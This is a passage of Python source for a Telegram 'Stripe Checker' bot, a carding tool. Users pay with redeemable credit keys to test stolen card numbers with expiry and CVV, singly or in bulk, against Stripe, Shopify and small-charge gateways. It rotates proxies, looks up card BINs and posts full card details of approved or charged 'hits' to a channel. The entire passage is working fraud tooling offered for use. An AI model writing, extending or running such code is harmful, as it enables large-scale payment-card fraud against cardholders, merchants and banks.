        return False, f"Key expired! Keys must be redeemed within {KEY_EXPIRY_MINUTES} minutes.", None
    key_info["status"] = "redeemed"
    key_info["redeemed_by"] = user_id
    if user_id not in user_credits:
        user_credits[user_id] = 0
    user_credits[user_id] += key_info["credits"]
    save_data()
    return True, "Success", user_credits[user_id]

def check_access_cost(user_id, cost):
    if user_id == OWNER_ID:
        return True, None
    if user_id not in user_credits or user_credits[user_id] < cost:
        return False, f"Insufficient credits! Need {cost} credits per check. Use <code>/redeem [key]</code> to add credits."
    return True, None

def deduct_credits(user_id, amount=CREDIT_COST_PER_CHECK):
    if user_id == OWNER_ID:
        return True
    if user_id not in user_credits:
        return False
    if user_credits[user_id] < amount:
        return False
    user_credits[user_id] -= amount
    save_data()
    return True

def get_user_credits(user_id):
    if user_id == OWNER_ID:
        return "∞ (ØWNΞR)"
    return user_credits.get(user_id, 0)

# ============================================
# BIN LOOKUP
# ============================================
def get_bin_info(bin_number):
    try:
        req = requests.get(f"https://bins.antipublic.cc/bins/{bin_number}", timeout=30)
        req.raise_for_status()
        data = req.json()
        return {
            "brand": data.get("brand", "Unknown"), "card_type": data.get("type", "Unknown"),
            "level": data.get("level", "Unknown"), "bank": data.get("bank", "Unknown"),
            "country_name": data.get("country_name", "Unknown"), "country_flag": data.get("country_flag", ""),
        }
    except Exception:
        return {"brand": "Unknown", "card_type": "Unknown", "level": "Unknown", "bank": "Unknown", "country_name": "Unknown", "country_flag": ""}

# ============================================
# FORMATTING & CHANNEL HIT SENDER
# ============================================
def get_owner_tag(user_id):
    return "🎭 Owner" if user_id == OWNER_ID else "👤 User"

def format_hit_for_channel(card_data, result, bin_data, gateway_name, user_id, site_url=""):
    """Build the channel post for a hit. Returns None for non-hit results.
    FIX: previous code referenced an undefined `site_display`, which raised NameError
    and silently broke channel forwarding. Now properly built and the actual user
    (username + id) is shown instead of always the owner.
    """
    try:
        cc, mm, yy, cvv = card_data["cc"], card_data["mm"], card_data["yy"], card_data["cvv"]
        status = str(result.get("status", "")).upper()
        msg = result.get("msg", "")
        price = result.get("price", "")

        bin_info = f"{bin_data['brand'].upper()} - {bin_data['card_type'].upper()} - {bin_data['level'].upper()}"
        country = f"{bin_data['country_name'].upper()} {bin_data['country_flag']}"
        owner_tag = get_owner_tag(user_id)

        # Properly build site display line (was the bug that broke channel forwarding)
        site_display = f"\n[•] Site » {site_url}" if site_url else ""

        # Show the user who actually got the hit
        user_handle = get_user_display(user_id)

        if status in ("APPROVED", "CHARGED", "SUCCESS"):
            if "SC" in gateway_name or "SD" in gateway_name or "Charge" in gateway_name:
                price_str = price if price else ("$1.00" if "SC" in gateway_name else "$2.00")
                text = f"""#𝙲𝙹𝙰𝚈 · <b>CHARGED HIT DETECTED</b> ✅
[•] Gateway » {gateway_name} · Charge {price_str}
[•] Status » Charged ✅
[•] Response » {msg}
[•] Charge » {price_str} USD
[•] Card » <code>{cc}|{mm}|{yy}|{cvv}</code>
[•] BIN » {bin_info}
[•] Country » {country}{site_display}
[•] Hit By » {user_handle} · <code>{user_id}</code> · {owner_tag}
<b>𝘾𝙅𝘼𝙔 🚬</b> · Payment captured · Funds taken successfully"""
            else:
                text = f"""#𝙲𝙹𝙰𝚈 · <b>APPROVED HIT DETECTED</b> ✅
[•] Gateway » {gateway_name} · CARD AUTHENTICATED
[•] Status » APPROVED ✅
[•] Response » {msg}
[•] Card » <code>{cc}|{mm}|{yy}|{cvv}</code>
[•] BIN » {bin_info}
[•] Country » {country}{site_display}
[•] Hit By » {user_handle} · <code>{user_id}</code> · {owner_tag}
<b>𝘾𝙅𝘼𝙔 🚬</b>"""
            return text

        elif status in ("3DS_REQUIRED", "OTP_REQUIRED", "OTP"):
            text = f"""#𝙲𝙹𝙰𝚈 · <b>3DS / OTP HIT DETECTED</b> 🛡️
[•] Gateway » {gateway_name} · 3DS REQUIRED
[•] Status » 3DS / OTP 🛡️
[•] Response » {msg}
[•] Card » <code>{cc}|{mm}|{yy}|{cvv}</code>
[•] BIN » {bin_info}
[•] Country » {country}{site_display}
[•] Hit By » {user_handle} · <code>{user_id}</code> · {owner_tag}
<b>𝘾𝙅𝘼𝙔 🚬</b>"""
            return text

        return None
    except Exception as e:
        print(f"format_hit_for_channel error: {e}")
        return None

def format_as_result(card_data, result, bin_data, user_id=0):
    cc, mm, yy, cvv = card_data["cc"], card_data["mm"], card_data["yy"], card_data["cvv"]
    status = result["status"]
    msg = result["msg"]
    bin_info = f"{bin_data['brand'].upper()} - {bin_data['card_type'].upper()} - {bin_data['level'].upper()}"
    bank = bin_data['bank'].upper()
    country = f"{bin_data['country_name'].upper()} {bin_data['country_flag']}"

    if status in ("APPROVED", "CHARGED", "SUCCESS"):
        return f"""〔#Auto Stripe〕〔APPROVED ✅〕
━━━━━━━━━━━━━━━━━━
⌬ Card: <code>{cc}|{mm}|{yy}|{cvv}</code>
⌬ Status: APPROVED ✅
⌬ Response: ✅ {msg}
━━━━━━━━━━━━━━━━━━
⌬ Bin: {bin_info}
⌬ Bank: {bank}
⌬ Country: {country}
━━━━━━━━━━━━━━━━━━"""
    elif status in ("3DS_REQUIRED", "OTP_REQUIRED", "OTP"):
        return f"""〔#Auto Stripe〕〔3DS 🛡️〕
━━━━━━━━━━━━━━━━━━
⌬ Card: <code>{cc}|{mm}|{yy}|{cvv}</code>
⌬ Status: 3DS_REQUIRED
⌬ Response: 🛡️ {msg}
━━━━━━━━━━━━━━━━━━
⌬ Bin: {bin_info}
⌬ Bank: {bank}
⌬ Country: {country}
━━━━━━━━━━━━━━━━━━"""
    else:
        resp_text = msg.upper() if msg else "CARD_DECLINED"
        return f"""〔#Auto Stripe〕〔DECLINED ❌〕
━━━━━━━━━━━━━━━━━━
⌬ Card: <code>{cc}|{mm}|{yy}|{cvv}</code>
⌬ Status: DECLINED
⌬ Response: ❌ {resp_text}
━━━━━━━━━━━━━━━━━━
⌬ Bin: {bin_info}
⌬ Bank: {bank}
⌬ Country: {country}
━━━━━━━━━━━━━━━━━━"""

def format_gate_result(card_data, result, bin_data, gateway_name, user_id=0):
    cc, mm, yy, cvv = card_data["cc"], card_data["mm"], card_data["yy"], card_data["cvv"]
    status = result["status"]
    msg = result.get("msg", "Unknown")
    bin_info = f"{bin_data['brand'].upper()} - {bin_data['card_type'].upper()} - {bin_data['level'].upper()}"
    bank = bin_data.get('bank', 'UNKNOWN').upper()
    country = f"{bin_data['country_name'].upper()} {bin_data['country_flag']}"

    if status in ("APPROVED", "CHARGED", "SUCCESS"):
        emoji = "✅"
    elif status in ("3DS_REQUIRED", "OTP_REQUIRED", "OTP"):
        emoji = "🛡️"
    elif status == "DECLINED":
        emoji = "❌"
    else:
        emoji = "⚠️"

    extra = ""
    if "price" in result and result["price"]:
        extra += f"\n⌬ Price: {result['price']}"

    return f"""〔#{gateway_name}〕〔{status} {emoji}〕
━━━━━━━━━━━━━━━━━━
⌬ Card: <code>{cc}|{mm}|{yy}|{cvv}</code>
⌬ Status: {status}
⌬ Response: {emoji} {msg}{extra}
━━━━━━━━━━━━━━━━━━
⌬ Bin: {bin_info}
⌬ Bank: {bank}
⌬ Country: {country}
━━━━━━━━━━━━━━━━━━"""

# ============================================
# SAFE MESSAGE HELPERS
# ============================================
async def safe_send(context, chat_id, text, reply_markup=None, parse_mode="HTML"):
    try:
        return await context.bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode, disable_web_page_preview=True)
    except (TimedOut, NetworkError):
        await asyncio.sleep(1)
        try:
            return await context.bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode, disable_web_page_preview=True)
        except Exception:
            return None
    except Exception:
        return None

async def safe_edit(msg, text, reply_markup=None, parse_mode="HTML"):
    try:
        return await msg.edit_text(text=text, reply_markup=reply_markup, parse_mode=parse_mode)
    except BadRequest as e:
        if "Message is not modified" in str(e):
            return msg
        return None
    except Exception:
        return None

async def send_to_channel(context, text):
    """Forward a hit to the channel. Wrapped so a failure here cannot break the
    mass-check loop."""
    if not text:
        return
    try:
        await context.bot.send_message(
            chat_id=CHARGE_CHANNEL,
            text=text,
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
    except Exception as e:
        print(f"⚠️ Channel forwarding failed: {e}")

# ============================================
# STATIC MESSAGES
# ============================================
WELCOME_MESSAGE = """👤 <b>Hey, Welcome!</b>

I'm a Stripe Checker Bot.

Choose a gate below to get started ⬇️"""

NO_ACCESS_MESSAGE = f"""⚠️ <b>INSUFFICIENT CREDITS</b>
━━━━━━━━━━━━━━━━━━━

💸 Cost: {AS_CREDIT_COST} credits/check
📦 Each key: {CREDITS_PER_KEY} credits

> <code>/redeem [key]</code> to add credits

━━━━━━━━━━━━━━━━━━━"""

def get_gate_info():
    return f"""💳 <b>𝗔𝗨𝗧𝗢 𝗦𝗧𝗥𝗜𝗣𝗘 𝗚𝗔𝗧𝗘𝗪𝗔𝗬</b>
━━━━━━━━━━━━━━━━━━━━━━━
💸 Cost: {AS_CREDIT_COST} Credits per Request
👑 Access: VIP Exclusive

[⚡ Gateway] Auto Stripe • Smart Auth
• <code>/as</code> → Single Check

[🚀 Gateway] Auto Stripe • Mass
• <code>/astxt</code> → Mass Check (TXT File)
━━━━━━━━━━━━━━━━━━━━━━━
📡 Status: 🟢 ONLINE • STABLE
━━━━━━━━━━━━━━━━━━━━━━━"""

def format_credit_info(user_id):
    credits = get_user_credits(user_id)
    if credits == 0:
        return f"""💎 <b>CREDIT INFORMATION</b>
━━━━━━━━━━━━━━━━━━
❌ No credits found!
> <code>/redeem [key]</code> adds {CREDITS_PER_KEY} credits
━━━━━━━━━━━━━━━━━━"""
    checks_as = "∞" if isinstance(credits, str) else credits // AS_CREDIT_COST
    proxy_status = get_proxy_status_text(user_id)
    as_site = get_as_site()
    return f"""💎 <b>CREDIT INFORMATION</b>
━━━━━━━━━━━━━━━━━━
💰 Credits: {credits}
💳 AS Checks: {checks_as} ({AS_CREDIT_COST}cr)
🌐 Proxy: {proxy_status}
🔗 AS Site: {as_site if as_site else "Not Set"}
━━━━━━━━━━━━━━━━━━"""

# ============================================
# COMMAND HANDLERS
# ============================================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cache_user_info(update.effective_user)
    keyboard = [
        [InlineKeyboardButton("💳 Auto Stripe", callback_data="gate_as"),
         InlineKeyboardButton("💰 Charge Gate", callback_data="gate_charge")],
        [InlineKeyboardButton("🛒 Shopify Gate", callback_data="gate_shopify"),
         InlineKeyboardButton("🛠 Tools", callback_data="tool_menu")],
        [InlineKeyboardButton("💎 Credits", callback_data="credit_info")]
    ]
    if update.effective_user.id == OWNER_ID:
        keyboard.append([InlineKeyboardButton("🔒 Admin Panel", callback_data="admin_panel")])
    await safe_send(context, update.effective_chat.id, WELCOME_MESSAGE, InlineKeyboardMarkup(keyboard))

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = f"""🆘 <b>𝗛𝗘𝗟𝗣 𝗠𝗘𝗡𝗨</b>
━━━━━━━━━━━━━━━━━━━━━━━

💳 <b>𝗔𝘂𝘁𝗼 𝗦𝘁𝗿𝗶𝗽𝗲:</b>
  <code>/as cc|mm|yy|cvv</code> - Single
  <code>/astxt</code> - Mass (TXT file)

💰 <b>𝗖𝗵𝗮𝗿𝗴𝗲:</b>
  <code>/sc cc|mm|yy|cvv</code> - $1 Single
  <code>/sd cc|mm|yy|cvv</code> - $2 Single
  <code>/msc</code> - $1 Mass
  <code>/msd</code> - $2 Mass

🛒 <b>𝗦𝗵𝗼𝗶𝗳𝘆:</b>
  <code>/sh cc|mm|yy|cvv</code> - Single
  <code>/msh</code> - Mass

🛠 <b>𝗧𝗼𝗼𝗹𝘀:</b>
  <code>/chkbin bin</code> - Check BIN
  <code>/gen pattern count</code> - Gen Cards
  <code>/credits</code> - View Credits
  <code>/redeem key</code> - Redeem Key
  <code>/fl</code> - Send Hit Feedback Screenshot

━━━━━━━━━━━━━━━━━━━━━━━
💸 Cost: {AS_CREDIT_COST} credits/check
📦 Key: {CREDITS_PER_KEY} credits"""
    await safe_send(context, update.effective_chat.id, text)

# ============================================
# FEEDBACK COMMAND (/fl)
# ============================================
async def fl_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)

    if update.message.reply_to_message and update.message.reply_to_message.photo:
        photo_id = update.message.reply_to_message.photo[-1].file_id
        text_caption = " ".join(context.args) if context.args else ""
        caption = f"📸 <b>𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞 𝗦𝗨𝗕𝗠𝗜𝗧𝗧𝗘𝗗</b>\n━━━━━━━━━━━━━━━━━━\n👤 User: {get_user_display(user_id)}\n🆔 ID: <code>{user_id}</code>\n💬 Note: {text_caption}"
        try:
            await context.bot.send_photo(chat_id=FEEDBACK_CHANNEL, photo=photo_id, caption=caption, parse_mode="HTML")
            await safe_send(context, update.effective_chat.id, "✅ Feedback sent successfully!")
        except Exception:
            await safe_send(context, update.effective_chat.id, "❌ Failed to send feedback to channel.")
        return

    set_user_state(user_id, {"action": "waiting_feedback"})
    await safe_send(context, update.effective_chat.id, "📸 Please send the screenshot of your hit/issue as a photo to submit feedback.\n(You can type extra info in the photo caption)")

# ============================================
# AS SINGLE COMMAND
# ============================================
async def as_single_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    as_site = get_as_site()

    if not as_site:
        await safe_send(context, update.effective_chat.id, "⚠️ Auto Stripe site not set!\nAdmin needs to set site using <code>/setas</code>")
        return

    has_access, _ = check_access_cost(user_id, AS_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE)
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗨𝘀𝗮𝗴𝗲 〗\n━━━━━━━━━━━━━━━━━━\n<code>/as cc|mm|yy|cvv</code>\n━━━━━━━━━━━━━━━━━━")
        return

    card_str = " ".join(context.args)
    card_data = parse_card_universal(card_str)

    if not card_data:
        await safe_send(context, update.effective_chat.id, "❌ Invalid card format!\nUse: <code>cc|mm|yy|cvv</code>")
        return

    processing_msg = await safe_send(context, update.effective_chat.id,
                                     f"⏳ Checking card...\n💳 <code>{card_data['cc'][:6]}xxxxxx{card_data['cc'][-4:]}</code>")

    deduct_credits(user_id, AS_CREDIT_COST)

    proxy = get_proxy(user_id)
    normalized_site = normalize_as_url(as_site)

    result = await run_check_as_async(card_data, normalized_site, proxy)

    bin_data = get_bin_info(card_data['cc'][:6])
    result_text = format_as_result(card_data, result, bin_data, user_id)

    await safe_edit(processing_msg, result_text)

    channel_text = format_hit_for_channel(card_data, result, bin_data, "Auto Stripe", user_id, normalized_site)
    if channel_text:
        await send_to_channel(context, channel_text)

# ============================================
# OTHER SINGLE COMMANDS (SC, SD, SH)
# ============================================
async def sc_single_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, SC_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(SC_CREDIT_COST)))
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗨𝘀𝗮𝗴𝗲 〗\n━━━━━━━━━━━━━━━━━━\n<code>/sc cc|mm|yy|cvv</code>\n━━━━━━━━━━━━━━━━━━")
        return

    card_str = " ".join(context.args)
    card_data = parse_card_universal(card_str)

    if not card_data:
        await safe_send(context, update.effective_chat.id, "❌ Invalid card format!\nUse: <code>cc|mm|yy|cvv</code>")
        return

    processing_msg = await safe_send(context, update.effective_chat.id, f"⏳ Checking SC $1...\n💳 <code>{card_data['cc'][:6]}xxxxxx{card_data['cc'][-4:]}</code>")
    deduct_credits(user_id, SC_CREDIT_COST)
    proxy = get_proxy(user_id)

    loop = asyncio.get_running_loop()
    result = await loop.run_in_executor(thread_executor, run_check_sc, card_data, proxy)

    bin_data = get_bin_info(card_data['cc'][:6])
    result_text = format_gate_result(card_data, result, bin_data, "SC $1 Charge", user_id)

    await safe_edit(processing_msg, result_text)

    channel_text = format_hit_for_channel(card_data, result, bin_data, "SC Gateway", user_id)
    if channel_text:
        await send_to_channel(context, channel_text)

async def sd_single_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, SD_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(SD_CREDIT_COST)))
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗨𝘀𝗮𝗴𝗲 〗\n━━━━━━━━━━━━━━━━━━\n<code>/sd cc|mm|yy|cvv</code>\n━━━━━━━━━━━━━━━━━━")
        return

    card_str = " ".join(context.args)
    card_data = parse_card_universal(card_str)

    if not card_data:
        await safe_send(context, update.effective_chat.id, "❌ Invalid card format!\nUse: <code>cc|mm|yy|cvv</code>")
        return

    processing_msg = await safe_send(context, update.effective_chat.id, f"⏳ Checking SD $2...\n💳 <code>{card_data['cc'][:6]}xxxxxx{card_data['cc'][-4:]}</code>")
    deduct_credits(user_id, SD_CREDIT_COST)
    proxy = get_proxy(user_id)

    loop = asyncio.get_running_loop()
    result = await loop.run_in_executor(thread_executor, run_check_sd, card_data, proxy)

    bin_data = get_bin_info(card_data['cc'][:6])
    result_text = format_gate_result(card_data, result, bin_data, "SD $2 Charge", user_id)

    await safe_edit(processing_msg, result_text)

    channel_text = format_hit_for_channel(card_data, result, bin_data, "SD Gateway", user_id)
    if channel_text:
        await send_to_channel(context, channel_text)

async def sh_single_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, CREDIT_COST_PER_CHECK)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(CREDIT_COST_PER_CHECK)))
        return

    if not context.args:
        await safe_send(context, update.effective_chat.id, "〖 𝗨𝘀𝗮𝗴𝗲 〗\n━━━━━━━━━━━━━━━━━━\n<code>/sh cc|mm|yy|cvv</code>\n━━━━━━━━━━━━━━━━━━")
        return

    card_str = " ".join(context.args)
    card_data = parse_card_universal(card_str)

    if not card_data:
        await safe_send(context, update.effective_chat.id, "❌ Invalid card format!\nUse: <code>cc|mm|yy|cvv</code>")
        return

    processing_msg = await safe_send(context, update.effective_chat.id, f"⏳ Checking Shopify...\n💳 <code>{card_data['cc'][:6]}xxxxxx{card_data['cc'][-4:]}</code>")
    deduct_credits(user_id, CREDIT_COST_PER_CHECK)

    loop = asyncio.get_running_loop()
    result, site_idx = await loop.run_in_executor(thread_executor, run_check_shopify_with_rotation, card_data, user_id)

    bin_data = get_bin_info(card_data['cc'][:6])
    result_text = format_gate_result(card_data, result, bin_data, "Shopify Gate", user_id)

    await safe_edit(processing_msg, result_text)

    channel_text = format_hit_for_channel(card_data, result, bin_data, "Shopify Gateway", user_id, result.get("site_url", ""))
    if channel_text:
        await send_to_channel(context, channel_text)

# ============================================
# MASS TXT COMMANDS
# ============================================
async def as_mass_txt_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    as_site = get_as_site()

    if not as_site:
        await safe_send(context, update.effective_chat.id, "⚠️ Auto Stripe site not set!\nAdmin needs to set site using <code>/setas</code>")
        return

    has_access, _ = check_access_cost(user_id, AS_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE)
        return

    set_user_state(user_id, {"action": "waiting_astxt"})
    await safe_send(context, update.effective_chat.id, "📂 Send TXT file with cards (one per line)\nFormat: <code>cc|mm|yy|cvv</code>\nGateway: Auto Stripe")

async def msc_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, SC_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(SC_CREDIT_COST)))
        return
    set_user_state(user_id, {"action": "waiting_msctxt"})
    await safe_send(context, update.effective_chat.id, "📂 Send TXT file with cards (one per line)\nFormat: <code>cc|mm|yy|cvv</code>\nGateway: SC $1 Charge")

async def msd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, SD_CREDIT_COST)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(SD_CREDIT_COST)))
        return
    set_user_state(user_id, {"action": "waiting_msdtxt"})
    await safe_send(context, update.effective_chat.id, "📂 Send TXT file with cards (one per line)\nFormat: <code>cc|mm|yy|cvv</code>\nGateway: SD $2 Charge")

async def msh_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    has_access, _ = check_access_cost(user_id, CREDIT_COST_PER_CHECK)
    if not has_access:
        await safe_send(context, update.effective_chat.id, NO_ACCESS_MESSAGE.replace(str(AS_CREDIT_COST), str(CREDIT_COST_PER_CHECK)))
        return
    set_user_state(user_id, {"action": "waiting_mshtxt"})
    await safe_send(context, update.effective_chat.id, "📂 Send TXT file with cards (one per line)\nFormat: <code>cc|mm|yy|cvv</code>\nGateway: Shopify")

# --------------------------------------------
# Concurrent worker for AS mass check
# --------------------------------------------
async def _as_worker(card_str, user_id, normalized_site, context, sem, gate_id="mass_as"):
    if get_stop_flag(user_id, gate_id):
        return
    async with sem:
        if get_stop_flag(user_id, gate_id):
            return

        card_data = parse_card_universal(card_str)
        if not card_data:
            update_live_stats(user_id, card_str, "INVALID FORMAT", "ERROR", "as")
            return

        if not deduct_credits(user_id, AS_CREDIT_COST):
            update_live_stats(user_id, card_str, "NO CREDITS", "ERROR", "as")
            return

        proxy = get_proxy(user_id)
        try:
            result = await run_check_as_async(card_data, normalized_site, proxy)
        except Exception as e:
            result = {"status": "ERROR", "msg": str(e)[:100], "time": 0}

        status = result.get("status", "ERROR")
        update_live_stats(user_id, card_str, result.get("msg", ""), status, "as")

        if is_proxy_failure(result) and is_proxy_enabled(user_id):
            rotate_proxy(user_id)

        try:
            channel_text = format_hit_for_channel(
                card_data, result, get_bin_info(card_data['cc'][:6]),
                "Auto Stripe", user_id, normalized_site
            )
            if channel_text:
                await send_to_channel(context, channel_text)
        except Exception as e:
            print(f"⚠️ AS worker channel send failed: {e}")

async def process_astxt_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    state = get_user_state(user_id)

    if not state or state.get("action") != "waiting_astxt":
        return

    clear_user_state(user_id)

    if not update.message.document:
        await safe_send(context, update.effective_chat.id, "❌ Please send a TXT file!")
        return

    as_site = get_as_site()
    if not as_site:
        await safe_send(context, update.effective_chat.id, "⚠️ AS site not set!")
        return

    try:
        file = await update.message.document.get_file()
        file_content = await file.download_as_bytearray()
        text = file_content.decode('utf-8', errors='ignore')
        cards = [line.strip() for line in text.split('\n') if line.strip() and '|' in line]
    except Exception as e:
        await safe_send(context, update.effective_chat.id, f"❌ Error reading file: {str(e)[:50]}")
        return

    if not cards:
        await safe_send(context, update.effective_chat.id, "❌ No valid cards found in file!")
        return

    total_cost = len(cards) * AS_CREDIT_COST
    if user_id != OWNER_ID:
        available = user_credits.get(user_id, 0)
        if available < total_cost:
            await safe_send(context, update.effective_chat.id, f"❌ Need {total_cost} credits but only have {available}!")
            return

    set_stop_flag(user_id, False, "mass_as")
    init_live_stats(user_id, "as")

    start_msg = await safe_send(context, update.effective_chat.id,
                                f"▰▰▰▱▱ <b>STARTING AS CHECK</b>\n━━━━━━━━━━━━━━━━━━\n📊 Cards: {len(cards)}\n🔗 Site: {as_site}\n⚡ Threads: {MASS_CONCURRENCY}\n━━━━━━━━━━━━━━━━━━")

    user_messages[user_id] = start_msg
    anim_task = asyncio.create_task(run_live_animation(user_id, "mass_as"))

    normalized_site = normalize_as_url(as_site)

    sem = asyncio.Semaphore(MASS_CONCURRENCY)
    tasks = [
        asyncio.create_task(_as_worker(card_str, user_id, normalized_site, context, sem, "mass_as"))
        for card_str in cards
    ]

    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    finally:
        set_stop_flag(user_id, True, "mass_as")
        anim_task.cancel()
        try:
            await anim_task
        except Exception:
            pass
        # reset stop flag for next run
        set_stop_flag(user_id, False, "mass_as")

    stats = get_live_stats(user_id)
    final_text = f"""✅ <b>CHECK COMPLETED</b>
━━━━━━━━━━━━━━━━━━
📊 Total: {stats['total']}
✅ Approved: {stats['approved']}
❌ Declined: {stats['declined']}
🛡️ 3DS: {stats['3ds']}
━━━━━━━━━━━━━━━━━━
🔗 Gateway: Auto Stripe"""

    await safe_edit(user_messages.get(user_id), final_text)
    user_messages.pop(user_id, None)
    live_stats.pop(user_id, None)

# --------------------------------------------
# Concurrent worker for SC/SD/Shopify mass check
# --------------------------------------------
async def _gate_worker(card_str, user_id, gate_info, action, context, sem, loop):
    if get_stop_flag(user_id, gate_info["id"]):
        return
    async with sem:
        if get_stop_flag(user_id, gate_info["id"]):
            return

        card_data = parse_card_universal(card_str)
        if not card_data:
            update_live_stats(user_id, card_str, "INVALID FORMAT", "ERROR", gate_info["id"])
            return

        if not deduct_credits(user_id, gate_info["cost"]):
            update_live_stats(user_id, card_str, "NO CREDITS", "ERROR", gate_info["id"])
            return

        proxy = get_proxy(user_id)
        site_val = ""

        try:
            if action == "waiting_mshtxt":
                result, site_idx = await loop.run_in_executor(thread_executor, gate_info["func"], card_data, user_id)
                site_val = result.get("site_url", "")
            else:
                result = await loop.run_in_executor(thread_executor, gate_info["func"], card_data, proxy)
        except Exception as e:
            result = {"status": "ERROR", "msg": str(e)[:100], "time": 0}

        status = result.get("status", "ERROR")
        update_live_stats(user_id, card_str, result.get("msg", ""), status, gate_info["id"])

        if is_proxy_failure(result) and is_proxy_enabled(user_id):
            rotate_proxy(user_id)

        try:
            channel_text = format_hit_for_channel(
                card_data, result, get_bin_info(card_data['cc'][:6]),
                gate_info['name'], user_id, site_val
            )
            if channel_text:
                await send_to_channel(context, channel_text)
        except Exception as e:
            print(f"⚠️ Gate worker channel send failed: {e}")

async def process_mass_file(update: Update, context: ContextTypes.DEFAULT_TYPE, action: str):
    user_id = update.effective_user.id
    cache_user_info(update.effective_user)
    clear_user_state(user_id)

    if not update.message.document:
        await safe_send(context, update.effective_chat.id, "❌ Please send a TXT file!")
        return

    gate_map = {
        "waiting_msctxt": {"cost": SC_CREDIT_COST, "name": "SC Gateway", "id": "mass_sc", "func": run_check_sc},
        "waiting_msdtxt": {"cost": SD_CREDIT_COST, "name": "SD Gateway", "id": "mass_sd", "func": run_check_sd},
        "waiting_mshtxt": {"cost": CREDIT_COST_PER_CHECK, "name": "Shopify Gateway", "id": "mass_shopify", "func": run_check_shopify_with_rotation}
    }

    gate_info = gate_map.get(action)
    if not gate_info:
        return

    try:
        file = await update.message.document.get_file()
        file_content = await file.download_as_bytearray()
        text = file_content.decode('utf-8', errors='ignore')
        cards = [line.strip() for line in text.split('\n') if line.strip() and '|' in line]
    except Exception as e:
        await safe_send(context, update.effective_chat.id, f"❌ Error reading file: {str(e)[:50]}")
        return

    if not cards:
        await safe_send(context, update.effective_chat.id, "❌ No valid cards found in file!")
        return

    total_cost = len(cards) * gate_info["cost"]
    if user_id != OWNER_ID:
        available = user_credits.get(user_id, 0)
        if available < total_cost:
            await safe_send(context, update.effective_chat.id, f"❌ Need {total_cost} credits but only have {available}!")
            return

    set_stop_flag(user_id, False, gate_info["id"])
    init_live_stats(user_id, gate_info["id"])

    start_msg = await safe_send(context, update.effective_chat.id,
                                f"▰▰▰▱▱ <b>STARTING MASS CHECK</b>\n━━━━━━━━━━━━━━━━━━\n📊 Cards: {len(cards)}\n🔗 Gate: {gate_info['name']}\n⚡ Threads: {MASS_CONCURRENCY}\n━━━━━━━━━━━━━━━━━━")

    user_messages[user_id] = start_msg
    anim_task = asyncio.create_task(run_live_animation(user_id, gate_info["id"]))

    loop = asyncio.get_running_loop()
    sem = asyncio.Semaphore(MASS_CONCURRENCY)

    tasks = [
        asyncio.create_task(_gate_worker(card_str, user_id, gate_info, action, context, sem, loop))
        for card_str in cards
    ]

    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    finally:
        set_stop_flag(user_id, True, gate_info["id"])
        anim_task.cancel()
        try:
            await anim_task
        except Exception:
            pass
        set_stop_flag(user_id, False, gate_info["id"])

    stats = get_live_stats(user_id)
    final_text = f"✅ <b>CHECK COMPLETED</b>\n━━━━━━━━━━━━━━━━━━\n📊 Total: {stats['total']}\n✅ Approved: {stats['approved']}\n❌ Declined: {stats['declined']}\n🛡️ 3DS: {stats['3ds']}\n━━━━━━━━━━━━━━━━━━\n🔗 Gateway: {gate_info['name']}"

    await safe_edit(user_messages.get(user_id), final_text)
    user_messages.pop(user_id, None)
    live_stats.pop(user_id, None)

# ============================================
# ADMIN: SET AS SITE
# ============================================
async def setas_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if user_id != OWNER_ID:
        await safe_send(context, update.effective_chat.id, "🔒 Owner only command!")
        return

    if not context.args:
        current = get_as_site()
        await safe_send(context, update.effective_chat.id,
